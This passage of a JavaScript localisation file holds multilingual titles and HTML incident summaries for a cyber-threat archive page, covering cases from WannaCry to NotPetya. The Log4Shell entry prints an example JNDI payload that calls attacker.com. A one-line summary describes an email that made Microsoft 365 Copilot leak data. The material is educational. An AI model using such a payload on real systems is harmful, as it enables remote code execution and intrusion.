const translations = {
    en: {
        exit_btn: "[ EXIT_TO_DASHBOARD ]",
        archive_title: "> DECLASSIFIED_INTELLIGENCE_ARCHIVE",
        status_line: "ACCESS_LEVEL: LEVEL_4 | STATUS: ENCRYPTED_LINK_ACTIVE",
        filter_all: "ALL_THREATS",
        filter_apt: "APT_GROUPS",
        filter_vuln: "VULNERABILITIES",
        archive_desc: "This database contains declassified technical analyses of high-profile cyber threats, Advanced Persistent Threats (APTs), and critical vulnerabilities. All data has been verified and sanitized for educational and research purposes.",
        read_more: "READ_FULL_ANALYSIS",
        case1_title: "APT: LAZARUS GROUP",
        case1_summary: "Analysis of state-sponsored cyber-espionage and financial heist operations linked to North Korea.",
        case2_title: "WANNACRY RANSOMWARE",
        case2_summary: "Technical breakdown of the global worm exploiting the EternalBlue (MS17-010) vulnerability.",
        case3_title: "MOVEit ZERO-DAY",
        case3_summary: "Analysis of the massive SQL injection (CVE-2023-34362) used for large-scale data exfiltration.",
        case4_title: "STUXNET WORM",
        case4_summary: "Deconstruction of the most sophisticated cyber-weapon designed for industrial sabotage.",
        case5_title: "REvil RANSOMWARE",
        case5_summary: "Analysis of the RaaS model and the supply chain attack against Kaseya VSA.",
        case6_title: "CROWDSTRIKE INCIDENT",
        case6_summary: "Technical post-mortem of the logic error in Channel File 291 that crashed 8.5M devices.",
        case7_title: "SOLARWINDS SUNBURST",
        case7_summary: "Deep dive into the supply chain compromise of the Orion platform by APT29.",
        case8_title: "LOG4SHELL (CVE-2021-44228)",
        case8_summary: "Analysis of the Java logging library vulnerability that set the internet on fire.",
        case9_title: "NSO PEGASUS SPYWARE",
        case9_summary: "Investigation into the zero-click mobile surveillance tool used against high-value targets.",
        case10_title: "COLONIAL PIPELINE",
        case10_summary: "Ransomware attack by DarkSide that paralyzed the US East Coast fuel supply.",
        case11_title: "LAPSUS$ OPERATIONS",
        case11_summary: "Teenage hacking group that breached NVIDIA, Microsoft, and Uber using social engineering.",
        case12_title: "SMART CONTRACT EXPLOIT",
        case12_summary: "Technical analysis of bridge vulnerabilities in decentralized finance (DeFi) networks.",
        case13_title: "LOCKBIT 3.0 (CRONOS)",
        case13_summary: "Deconstruction of the most prolific RaaS and the Operation Cronos takedown.",
        case14_title: "XZ UTILS BACKDOOR",
        case14_summary: "The sophisticated multi-year social engineering attack to backdoor the Linux SSH.",
        case15_title: "POST-QUANTUM TRANSITION",
        case15_summary: "Technical report on Harvest Now, Decrypt Later (HNDL) strategy and PQC migration.",
        case16_title: "UKRAINE GRID ATTACK 2015",
        case16_summary: "First confirmed cyberattack to black out a power grid: remote attackers opened substation breakers by hand.",
        case17_title: "INDUSTROYER / CRASHOVERRIDE",
        case17_summary: "First malware framework built to speak power-grid protocols and operate substation breakers on its own.",
        case18_title: "TRITON / TRISIS",
        case18_summary: "The first malware built to tamper with industrial safety systems, the controllers that prevent explosions.",
        case19_title: "NOTPETYA",
        case19_summary: "A destructive wiper disguised as ransomware, delivered through a Ukrainian accounting software update.",
        case20_title: "VIASAT KA-SAT / ACIDRAIN",
        case20_summary: "Satellite-modem wiper launched on day one of the invasion of Ukraine; the collateral damage reached European wind farms.",
        case21_title: "VOLT TYPHOON",
        case21_summary: "China-backed actor hiding inside US critical infrastructure with built-in tools, positioned to disrupt it in a crisis.",
        case22_title: "SALT TYPHOON",
        case22_summary: "China-backed espionage inside telecom carriers worldwide, reaching the systems used for court-ordered wiretaps.",
        case23_title: "CHANGE HEALTHCARE",
        case23_summary: "One stolen password on a portal without MFA disrupted US healthcare payments and exposed 192.7M people.",
        case24_title: "CITRIX BLEED (CVE-2023-4966)",
        case24_summary: "Memory leak in NetScaler gateways that handed out valid session tokens, bypassing both passwords and MFA.",
        case25_title: "IVANTI CONNECT SECURE",
        case25_summary: "Two chained VPN zero-days gave unauthenticated remote code execution; CISA issued an emergency directive.",
        case26_title: "EQUIFAX BREACH",
        case26_summary: "A known Struts flaw left unpatched for months led to one of the largest data breaches in US history.",
        case27_title: "ECHOLEAK (CVE-2025-32711)",
        case27_summary: "First known zero-click attack on an AI agent: one email made Microsoft 365 Copilot leak internal data."
    },
    it: {
        exit_btn: "[ DISCONNETTI ]",
        archive_title: "> ARCHIVIO_INTELLIGENCE_DECLASSIFICATO",
        status_line: "LIVELLO_ACCESSO: 4 | STATO: TUNNEL_CRITTOGRAFATO_ATTIVO",
        filter_all: "TUTTE_LE_MINACCE",
        filter_apt: "GRUPPI_APT",
        filter_vuln: "VULNERABILITÀ",
        archive_desc: "Questo database contiene analisi tecniche declassificate di minacce informatiche di alto profilo, Advanced Persistent Threats (APT) e vulnerabilità critiche. Tutti i dati sono stati verificati e bonificati per scopi educativi e di ricerca.",
        read_more: "LEGGI_ANALISI_COMPLETA",
        case1_title: "APT: GRUPPO LAZARUS",
        case1_summary: "Analisi delle operazioni di spionaggio informatico e furti finanziari legati alla Corea del Nord.",
        case2_title: "WANNACRY RANSOMWARE",
        case2_summary: "Analisi tecnica del worm che ha sfruttato la vulnerabilità EternalBlue (MS17-010).",
        case3_title: "MOVEit ZERO-DAY",
        case3_summary: "Analisi della SQL injection massiva (CVE-2023-34362) usata per l'esfiltrazione dati.",
        case4_title: "WORM STUXNET",
        case4_summary: "Decostruzione della più sofisticata arma informatica progettata per il sabotaggio industriale.",
        case5_title: "REvil RANSOMWARE",
        case5_summary: "Analisi del modello RaaS e dell'attacco supply chain contro Kaseya VSA.",
        case6_title: "INCIDENTE CROWDSTRIKE",
        case6_summary: "Post-mortem tecnico dell'errore logico nel Channel File 291 che ha bloccato 8.5M di dispositivi.",
        case7_title: "SOLARWINDS SUNBURST",
        case7_summary: "Analisi approfondita della compromissione della supply chain della piattaforma Orion da parte di APT29.",
        case8_title: "LOG4SHELL (CVE-2021-44228)",
        case8_summary: "Analisi della vulnerabilità nella libreria di logging Java che ha messo a rischio l'intero web.",
        case9_title: "SPYWARE NSO PEGASUS",
        case9_summary: "Indagine sullo strumento di sorveglianza mobile zero-click utilizzato contro bersagli ad alto profilo.",
        case10_title: "COLONIAL PIPELINE",
        case10_summary: "Attacco ransomware di DarkSide che ha paralizzato la fornitura di carburante sulla costa est degli USA.",
        case11_title: "OPERAZIONI LAPSUS$",
        case11_summary: "Gruppo hacker adolescente che ha violato NVIDIA, Microsoft e Uber tramite social engineering.",
        case12_title: "EXPLOIT SMART CONTRACT",
        case12_summary: "Analisi tecnica delle vulnerabilità dei bridge nelle reti di finanza decentralizzata (DeFi).",
        case13_title: "LOCKBIT 3.0 (CRONOS)",
        case13_summary: "Decostruzione del RaaS più prolifico e dell'operazione internazionale Cronos.",
        case14_title: "BACKDOOR XZ UTILS",
        case14_summary: "Il sofisticato attacco di ingegneria sociale pluriennale per inserire una backdoor in SSH su Linux.",
        case15_title: "TRANSIZIONE POST-QUANTUM",
        case15_summary: "Report tecnico sulla strategia 'Harvest Now, Decrypt Later' e sulla migrazione crittografica PQC.",
        case16_title: "ATTACCO ALLA RETE UCRAINA 2015",
        case16_summary: "Primo attacco informatico confermato a spegnere una rete elettrica: gli attaccanti hanno aperto a mano, da remoto, gli interruttori delle sottostazioni.",
        case17_title: "INDUSTROYER / CRASHOVERRIDE",
        case17_summary: "Primo framework malware costruito per parlare i protocolli della rete elettrica e comandare da solo gli interruttori delle sottostazioni.",
        case18_title: "TRITON / TRISIS",
        case18_summary: "Il primo malware costruito per manomettere i sistemi di sicurezza industriale, i controllori che evitano le esplosioni.",
        case19_title: "NOTPETYA",
        case19_summary: "Un wiper distruttivo travestito da ransomware, distribuito tramite l'aggiornamento di un software contabile ucraino.",
        case20_title: "VIASAT KA-SAT / ACIDRAIN",
        case20_summary: "Wiper per modem satellitari lanciato il primo giorno dell'invasione dell'Ucraina; i danni collaterali hanno raggiunto i parchi eolici europei.",
        case21_title: "VOLT TYPHOON",
        case21_summary: "Attore sostenuto dalla Cina nascosto nelle infrastrutture critiche USA con strumenti di sistema, in posizione per sabotarle in caso di crisi.",
        case22_title: "SALT TYPHOON",
        case22_summary: "Spionaggio sostenuto dalla Cina dentro gli operatori telefonici di tutto il mondo, fino ai sistemi usati per le intercettazioni giudiziarie.",
        case23_title: "CHANGE HEALTHCARE",
        case23_summary: "Una sola password rubata su un portale senza MFA ha bloccato i pagamenti sanitari USA ed esposto 192,7 milioni di persone.",
        case24_title: "CITRIX BLEED (CVE-2023-4966)",
        case24_summary: "Fuga di memoria nei gateway NetScaler che consegnava token di sessione validi, aggirando sia le password sia l'MFA.",
        case25_title: "IVANTI CONNECT SECURE",
        case25_summary: "Due zero-day della VPN concatenati davano esecuzione remota di codice senza autenticazione; CISA ha emesso una direttiva d'emergenza.",
        case26_title: "VIOLAZIONE EQUIFAX",
        case26_summary: "Una vulnerabilità nota di Struts lasciata senza patch per mesi ha portato a una delle più grandi violazioni di dati della storia USA.",
        case27_title: "ECHOLEAK (CVE-2025-32711)",
        case27_summary: "Il primo attacco zero-click noto contro un agente AI: una sola email faceva rivelare a Microsoft 365 Copilot dati interni."
    },
    es: {
        exit_btn: "[ DESCONECTAR ]",
        archive_title: "> ARCHIVO_DE_INTELIGENCIA_DESCLASIFICADO",
        status_line: "NIVEL_ACCESO: 4 | ESTADO: ENLACE_ENCRIPTADO_ACTIVO",
        filter_all: "TODAS_LAS_AMENAZAS",
        filter_apt: "GRUPOS_APT",
        filter_vuln: "VULNERABILIDADES",
        archive_desc: "Esta base de datos contiene análisis técnicos desclasificados de amenazas cibernéticas de alto perfil, Amenazas Persistentes Avanzadas (APT) y vulnerabilidades críticas. Todos los datos han sido verificados y sanitizados con fines educativos y de investigación.",
        read_more: "LEER_ANÁLISIS_COMPLETO",
        case1_title: "APT: GRUPO LAZARUS",
        case1_summary: "Análisis de operaciones de ciberespionaje y robos financieros vinculados a Corea del Norte.",
        case2_title: "WANNACRY RANSOMWARE",
        case2_summary: "Desglose técnico del gusano que explotó la vulnerabilidad EternalBlue (MS17-010).",
        case3_title: "MOVEit ZERO-DAY",
        case3_summary: "Análisis de la inyección SQL masiva (CVE-2023-34362) utilizada para la exfiltración de datos.",
        case4_title: "STUXNET WORM",
        case4_summary: "Deconstrucción del arma cibernética más sofisticada diseñada para el sabotaje industrial.",
        case5_title: "REvil RANSOMWARE",
        case5_summary: "Análisis del modelo RaaS y del ataque a la cadena de suministro contra Kaseya VSA.",
        case6_title: "INCIDENTE CROWDSTRIKE",
        case6_summary: "Post-mortem técnico del error lógico en el Channel File 291 que colapsó 8.5M de dispositivos.",
        case7_title: "SOLARWINDS SUNBURST",
        case7_summary: "Inmersión profunda en el compromiso de la cadena de suministro de la plataforma Orion por APT29.",
        case8_title: "LOG4SHELL (CVE-2021-44228)",
        case8_summary: "Análisis de la vulnerabilidad de la biblioteca de registro de Java que incendió Internet.",
        case9_title: "SPYWARE NSO PEGASUS",
        case9_summary: "Investigación sobre la herramienta de vigilancia móvil zero-click utilizada contra objetivos de alto valor.",
        case10_title: "COLONIAL PIPELINE",
        case10_summary: "Ataque de ransomware por DarkSide que paralizó el suministro de combustible de la costa este de EE. UU.",
        case11_title: "OPERACIONES LAPSUS$",
        case11_summary: "Grupo de piratas informáticos adolescentes que vulneró NVIDIA, Microsoft y Uber mediante ingeniería social.",
        case12_title: "EXPLOIT DE CONTRATOS INTELIGENTES",
        case12_summary: "Análisis técnico de vulnerabilidades de puentes en redes de finanzas descentralizadas (DeFi).",
        case13_title: "LOCKBIT 3.0 (CRONOS)",
        case13_summary: "Deconstrucción del RaaS más prolífico y el desmantelamiento de la Operación Cronos.",
        case14_title: "BACKDOOR XZ UTILS",
        case14_summary: "El sofisticado ataque de ingeniería social de varios años para crear una puerta trasera en el SSH de Linux.",
        case15_title: "TRANSICIÓN POST-CUÁNTICA",
        case15_summary: "Informe técnico sobre la estrategia Harvest Now, Decrypt Later (HNDL) y migración PQC.",
        case16_title: "ATAQUE A LA RED UCRANIANA 2015",
        case16_summary: "Primer ciberataque confirmado que dejó sin luz una red eléctrica: los atacantes abrieron a mano, en remoto, los interruptores de las subestaciones.",
        case17_title: "INDUSTROYER / CRASHOVERRIDE",
        case17_summary: "Primer framework de malware diseñado para hablar los protocolos de la red eléctrica y operar por sí solo los interruptores de las subestaciones.",
        case18_title: "TRITON / TRISIS",
        case18_summary: "El primer malware diseñado para manipular los sistemas de seguridad industrial, los controladores que evitan las explosiones.",
        case19_title: "NOTPETYA",
        case19_summary: "Un wiper destructivo disfrazado de ransomware, distribuido mediante la actualización de un software contable ucraniano.",
        case20_title: "VIASAT KA-SAT / ACIDRAIN",
        case20_summary: "Wiper de módems satelitales lanzado el primer día de la invasión de Ucrania; los daños colaterales alcanzaron a parques eólicos europeos.",
        case21_title: "VOLT TYPHOON",
        case21_summary: "Actor respaldado por China oculto en infraestructuras críticas de EE. UU. con herramientas del sistema, preparado para sabotearlas en una crisis.",
        case22_title: "SALT TYPHOON",
        case22_summary: "Espionaje respaldado por China dentro de operadores de telecomunicaciones de todo el mundo, hasta los sistemas de escuchas judiciales.",
        case23_title: "CHANGE HEALTHCARE",
        case23_summary: "Una sola contraseña robada en un portal sin MFA paralizó los pagos sanitarios de EE. UU. y expuso a 192,7 millones de personas.",
        case24_title: "CITRIX BLEED (CVE-2023-4966)",
        case24_summary: "Fuga de memoria en las pasarelas NetScaler que entregaba tokens de sesión válidos, eludiendo tanto contraseñas como MFA.",
        case25_title: "IVANTI CONNECT SECURE",
        case25_summary: "Dos días cero de la VPN encadenados daban ejecución remota de código sin autenticación; CISA emitió una directiva de emergencia.",
        case26_title: "BRECHA DE EQUIFAX",
        case26_summary: "Una vulnerabilidad conocida de Struts sin parchear durante meses provocó una de las mayores brechas de datos de la historia de EE. UU.",
        case27_title: "ECHOLEAK (CVE-2025-32711)",
        case27_summary: "El primer ataque zero-click conocido contra un agente de IA: un solo correo hacía que Microsoft 365 Copilot filtrara datos internos."
    }
};

const reportDetails = {
    en: {
        "case-1": `
            <strong>CONTEXT:</strong> State-sponsored actor (North Korea) focused on funding the regime bypassing international sanctions through massive cyber-heists and crypto theft.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Payload:</strong> Custom 'Manuscrypt' backdoor.</li>
                <li><strong>Execution:</strong> DLL Side-loading through legitimate signed binaries to bypass EDR.</li>
                <li><strong>C2 Infrastructure:</strong> Multi-tier proxy network masking exfiltration traffic.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Hundreds of millions of dollars stolen globally (e.g., Bangladesh Bank heist, Ronin Network). Severe compromise of DeFi platforms.<br><br>
            <strong>RESOLUTION:</strong> Enhanced SWIFT network security protocols, international sanctions, and freezing of laundered crypto assets by global task forces.
        `,
        "case-2": `
            <strong>CONTEXT:</strong> May 2017 global ransomware epidemic. The threat actors weaponized 'EternalBlue', an exploit allegedly developed by the NSA and leaked by the Shadow Brokers.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Exploitation:</strong> Buffer overflow in the SMBv1 protocol via crafted packets.</li>
                <li><strong>Propagation:</strong> DoublePulsar backdoor installed the payload spreading it automatically across LANs and WANs.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> 200,000+ computers infected in 150 countries. Critical disruption to the UK's NHS, FedEx, and global logistics, causing billions in damages.<br><br>
            <strong>RESOLUTION:</strong> A security researcher (Marcus Hutchins) registered a hardcoded "kill-switch" domain, halting the worm's spread. Microsoft issued emergency out-of-band patches (KB4012598).
        `,
        "case-3": `
            <strong>CONTEXT:</strong> May 2023 zero-day exploitation by the Cl0p ransomware gang targeting Progress Software's MOVEit Transfer, a managed file transfer (MFT) solution.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Injection:</strong> Unauthenticated SQL Injection (CVE-2023-34362) in the 'moveitisapi.dll' endpoint.</li>
                <li><strong>Web Shell:</strong> Deployment of 'human2.aspx' to manipulate Azure Blob Storage.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Exfiltration of highly sensitive data affecting over 60 million individuals and thousands of government and corporate entities worldwide.<br><br>
            <strong>RESOLUTION:</strong> Vendor released emergency patches. Organizations were forced to rotate all service account credentials, Azure SAS tokens, and audit IIS logs for exfiltration signs.
        `,
        "case-4": `
            <strong>CONTEXT:</strong> Discovered in 2010, widely believed to be a joint US-Israeli cyberweapon aimed at sabotaging Iran's nuclear enrichment program.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Zero-Days:</strong> Utilized four 0-days, including LNK vulnerability (CVE-2010-2568).</li>
                <li><strong>Payload:</strong> Injected code into Siemens Simatic S7-300 PLCs, altering centrifuge rotor speeds while spoofing normal telemetry to operators.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Physically destroyed approximately 1,000 nuclear centrifuges at the Natanz facility, significantly delaying the nuclear program. It changed the landscape of ICS/OT security forever.<br><br>
            <strong>RESOLUTION:</strong> The code eventually escaped into the wild. Siemens updated PLC firmware, and industries globally adopted strict air-gapping and zero-trust OT architecture.
        `,
        "case-5": `
            <strong>CONTEXT:</strong> July 2021 supply chain attack. The REvil gang compromised Kaseya VSA, a remote monitoring tool used by Managed Service Providers (MSPs).<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vector:</strong> Authentication bypass and arbitrary command execution on VSA servers.</li>
                <li><strong>Deployment:</strong> Pushed malicious payloads as legitimate "software updates" disabling Windows Defender via PowerShell.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Up to 1,500 downstream businesses encrypted globally. Massive operational downtime with an initial ransom demand of $70 million.<br><br>
            <strong>RESOLUTION:</strong> Kaseya shut down SaaS servers immediately and deployed patches. A universal decryptor key was later obtained through global law enforcement operations.
        `,
        "case-6": `
            <strong>CONTEXT:</strong> July 2024 global IT outage. Not a cyberattack, but a catastrophic failure in QA testing by cybersecurity vendor CrowdStrike during a routine sensor update.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Logic Error:</strong> Channel File 291 update contained an out-of-bounds memory read (null pointer reference).</li>
                <li><strong>Kernel Panic:</strong> As the Falcon sensor operates at Ring 0 (Kernel), the invalid read triggered an immediate BugCheck.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> 8.5 million Windows devices crashed into a Blue Screen of Death (BSOD) loop. Grounded flights globally, halted banking operations, and disrupted hospitals.<br><br>
            <strong>RESOLUTION:</strong> Required manual intervention (booting into Safe Mode to delete the corrupted .sys file). CrowdStrike subsequently completely overhauled their staged rollout and testing procedures.
        `,
        "case-7": `
            <strong>CONTEXT:</strong> 2020 State-sponsored supply chain attack (attributed to Russian SVR). Infiltrated the build process of SolarWinds Orion platform.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Backdoor:</strong> 'SUNBURST' malicious code injected into legitimate 'SolarWinds.Orion.Core.BusinessLayer.dll'.</li>
                <li><strong>Technique:</strong> 'Golden SAML' attacks to forge authentication tokens and bypass MFA, moving laterally to cloud environments.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Compromised dozens of US government agencies and Fortune 500 companies. Undetected exfiltration for over 9 months.<br><br>
            <strong>RESOLUTION:</strong> Full network rebuilds for affected entities. CISA issued emergency directives mandating disconnection of Orion instances.
        `,
        "case-8": `
            <strong>CONTEXT:</strong> Late 2021 discovery of a critical RCE in the ubiquitous Java logging library Apache Log4j (CVE-2021-44228).<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Mechanism:</strong> JNDI injection via LDAP/RMI lookups in log strings.</li>
                <li><strong>Exploit:</strong> Attacker sends a payload like <code>\${jndi:ldap://attacker.com/a}</code> to trigger remote code execution without authentication.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Affected billions of enterprise devices and cloud services (AWS, iCloud, Steam). Immediate massive scanning and exploitation by threat actors.<br><br>
            <strong>RESOLUTION:</strong> Global emergency patching to Log4j 2.17.1+. Widespread implementation of WAF rules to block JNDI lookup patterns.
        `,
        "case-9": `
            <strong>CONTEXT:</strong> Advanced zero-click spyware developed by NSO Group, used extensively for surveillance of journalists, activists, and world leaders.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vector:</strong> Zero-click exploits targeting iMessage (FORCEDENTRY - CVE-2021-30860) and WhatsApp.</li>
                <li><strong>Exploit:</strong> Malformed PDF utilizing JBIG2 compression to trigger an integer overflow in CoreGraphics.</li>
                <li><strong>Capability:</strong> Full access to microphone, camera, GPS, and encrypted messages (bypassing end-to-end encryption).</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Global human rights violations. Significant diplomatic fallout and exposure of extensive state surveillance programs.<br><br>
            <strong>RESOLUTION:</strong> Apple and Google implemented advanced hardware-level defenses (e.g., Lockdown Mode). NSO Group placed on the US Entity List.
        `,
        "case-10": `
            <strong>CONTEXT:</strong> May 2021 ransomware attack by the DarkSide group targeting the largest fuel pipeline in the United States.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Entry:</strong> Compromised legacy VPN account credentials (discovered in previous data breaches) lacking MFA.</li>
                <li><strong>Encryption:</strong> Targeted billing and IT systems, forcing a proactive operational shutdown of the OT network to prevent spread.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Panic buying and fuel shortages across the US East Coast. Company paid a $4.4M ransom in Bitcoin.<br><br>
            <strong>RESOLUTION:</strong> FBI successfully recovered a significant portion of the ransom. Issuance of US Executive Orders mandating stricter pipeline security regulations.
        `,
        "case-11": `
            <strong>CONTEXT:</strong> Highly capable teenage threat actor group that successfully breached major tech corporations using aggressive social engineering.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vector:</strong> SIM swapping, purchasing session tokens, and bribing insiders.</li>
                <li><strong>Execution:</strong> MFA fatigue attacks (spamming 2FA prompts until the user approves) and helpdesk social engineering to gain initial access.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Exfiltration of proprietary source code from NVIDIA, Microsoft (Bing/Cortana), Samsung, and Okta.<br><br>
            <strong>RESOLUTION:</strong> International law enforcement operation leading to the arrest of key members in the UK and Brazil. Increased industry focus on phishing-resistant MFA (FIDO2).
        `,
        "case-12": `
            <strong>CONTEXT:</strong> Escalating trend of massive financial thefts targeting vulnerabilities in Web3 protocols and cross-chain bridges.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Vulnerabilities:</strong> Logic errors in smart contracts, compromised private keys of bridge validators, and flash loan attacks manipulating price oracles.</li>
                <li><strong>Execution:</strong> Attackers exploit smart contract bugs to drain liquidity pools or mint unauthorized tokens.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Billions of dollars lost annually (e.g., Ronin Network $625M, Poly Network $610M). Severe destabilization of DeFi ecosystems.<br><br>
            <strong>RESOLUTION:</strong> Increased reliance on rigorous smart contract auditing, bug bounties, and implementation of decentralized validator networks.
        `,
        "case-13": `
            <strong>CONTEXT:</strong> Operation Cronos (2024), a multinational law enforcement task force that dismantled the infrastructure of LockBit, the world's most prolific RaaS.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Payload:</strong> LockBit Black (v3.0) utilizing fast, multi-threaded encryption and living-off-the-land (LotL) techniques.</li>
                <li><strong>Takedown:</strong> NCA and FBI compromised LockBit's primary administration environment, seizing source code, decryption keys, and affiliate data.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Disruption of thousands of potential attacks. Massive blow to the RaaS ecosystem and affiliate trust.<br><br>
            <strong>RESOLUTION:</strong> Release of a free decryption tool for victims. Indictments and sanctions against key LockBit operators globally.
        `,
        "case-14": `
            <strong>CONTEXT:</strong> 2024 discovery of a highly sophisticated, multi-year supply chain attack targeting the XZ Utils data compression library (CVE-2024-3094).<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Social Engineering:</strong> Threat actor 'Jia Tan' gained maintainer status over several years through persistent contributions.</li>
                <li><strong>Payload:</strong> Obfuscated backdoor injected into the build process, modifying <code>liblzma</code> to intercept SSH connections.</li>
                <li><strong>Execution:</strong> Allowed attackers to execute arbitrary code via SSH using a specific private key before authentication.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Averted a catastrophic global backdoor in major Linux distributions (Debian, Ubuntu, Fedora).<br><br>
            <strong>RESOLUTION:</strong> Discovered accidentally by a Microsoft engineer analyzing SSH latency. Immediate rollback of XZ Utils versions across all Linux distros.
        `,
        "case-15": `
            <strong>CONTEXT:</strong> The looming cryptographic crisis ('Q-Day') where Cryptographically Relevant Quantum Computers (CRQCs) break current public-key cryptography.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Threat:</strong> Shor's Algorithm running on a CRQC can factor large integers and solve discrete logarithms, rendering RSA, ECC, and Diffie-Hellman obsolete.</li>
                <li><strong>Strategy:</strong> Nation-states are employing 'Harvest Now, Decrypt Later' (HNDL) tactics, storing encrypted traffic for future decryption.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Total compromise of secure communications, digital signatures, and historical encrypted data.<br><br>
            <strong>RESOLUTION:</strong> NIST standardization of Post-Quantum Cryptography (PQC) algorithms (e.g., Kyber, Dilithium). Global push for cryptographic agility in enterprise systems.
        `,
        "case-16": `
            <strong>CONTEXT:</strong> On 23 December 2015, intrusions at three Ukrainian regional distribution companies (oblenergos) cut power to about 225,000 customers for one to six hours. The operation is attributed to Sandworm (Russian GRU).<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Initial Access:</strong> Spear-phishing emails with macro-laden Office documents dropping BlackEnergy3, months before the attack.</li>
                <li><strong>Execution:</strong> Harvested VPN credentials gave access to the SCADA network; the attackers drove the operators' own HMIs to open breakers remotely.</li>
                <li><strong>Recovery Denial:</strong> Malicious firmware bricked serial-to-Ethernet converters at the substations, KillDisk wiped workstations, and call centers were flooded by a telephone denial of service.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Up to six hours of blackout in midwinter. The utilities had to switch to manual operation, sending crews out to the substations.<br><br>
            <strong>RESOLUTION:</strong> Joint US investigation (ICS-CERT, NERC E-ISAC, SANS). Lessons: MFA on remote access, IT/OT segmentation, and manual-operation drills as part of incident response.
        `,
        "case-17": `
            <strong>CONTEXT:</strong> On 17 December 2016 a transmission substation near Kyiv was de-energized, cutting roughly a fifth of the capital's power consumption for about an hour. The malware was analyzed by ESET (Industroyer) and Dragos (CrashOverride) and is attributed to Sandworm.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Payloads:</strong> Four protocol modules (IEC 60870-5-101, IEC 60870-5-104, IEC 61850, OPC DA) send legitimate commands to switches and circuit breakers: no exploit needed.</li>
                <li><strong>Automation:</strong> A launcher fires the attack at a preset date and time; a wiper module then erases files to slow down recovery.</li>
                <li><strong>Protection Sabotage:</strong> A DoS tool exploits CVE-2015-5374 to make Siemens SIPROTEC protective relays unresponsive.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> A short outage, but the proof that grid attacks can be automated and reused against any operator relying on these standard protocols.<br><br>
            <strong>RESOLUTION:</strong> Operators restored service by switching to manual control. A successor, Industroyer2, was detected and stopped in Ukraine in April 2022. Lessons: monitor OT protocol traffic for anomalous commands and keep relay firmware patched.
        `,
        "case-18": `
            <strong>CONTEXT:</strong> In 2017 attackers reached the Schneider Electric Triconex Safety Instrumented System (SIS) of a petrochemical plant in Saudi Arabia. Flaws in their code tripped the plant into safe shutdown in June and again in August 2017, exposing the intrusion.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Access:</strong> Phishing for initial access, then lateral movement from IT to OT; the actors were inside for almost a year before reaching the SIS engineering workstation.</li>
                <li><strong>Payload:</strong> A framework disguised as a legitimate Triconex tool loaded an in-memory backdoor into the safety controllers' firmware.</li>
                <li><strong>Weakness Exploited:</strong> The controllers' physical key switch had been left in PROGRAM mode, which allowed remote changes to the safety logic.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Two unplanned shutdowns. The real danger: a disabled SIS combined with an attack on the process could have caused explosions or toxic releases.<br><br>
            <strong>RESOLUTION:</strong> The US attributed the tools to Russia's TsNIIKhM research institute and sanctioned it in 2020. Lessons: keep SIS controllers in RUN mode, isolate safety networks, and monitor engineering workstations.
        `,
        "case-19": `
            <strong>CONTEXT:</strong> On 27 June 2017 a backdoored update of M.E.Doc, Ukrainian tax-accounting software, released NotPetya. It spread from Ukraine to multinationals worldwide. The US and UK attributed it to the Russian military (GRU) in 2018.<br><br>
            <strong>TECHNICAL BREAKDOWN:</strong>
            <ul>
                <li><strong>Initial Access:</strong> Supply-chain compromise of the M.E.Doc update mechanism.</li>
                <li><strong>Propagation:</strong> EternalBlue and EternalRomance SMB exploits, plus stolen credentials reused through PsExec and WMI: even fully patched machines were infected.</li>
                <li><strong>Payload:</strong> Encrypts the disk's file table and displays a ransom note, but no working recovery existed: in practice, a wiper.</li>
            </ul><br>
            <strong>IMPACT & EFFECTS:</strong> Over $10 billion in estimated damages (Maersk, Merck, FedEx/TNT, Mondelez, Saint-Gobain). Merck alone reported about $870M in losses.<br><br>
            <strong>RESOLUTION:</strong> In 2020 the US indicted six officers of GRU Unit 74455 (Sandworm). Lessons: treat software updates as supply-chain risk, segment flat networks, and keep offline backups.
        `,
        "case-20": `
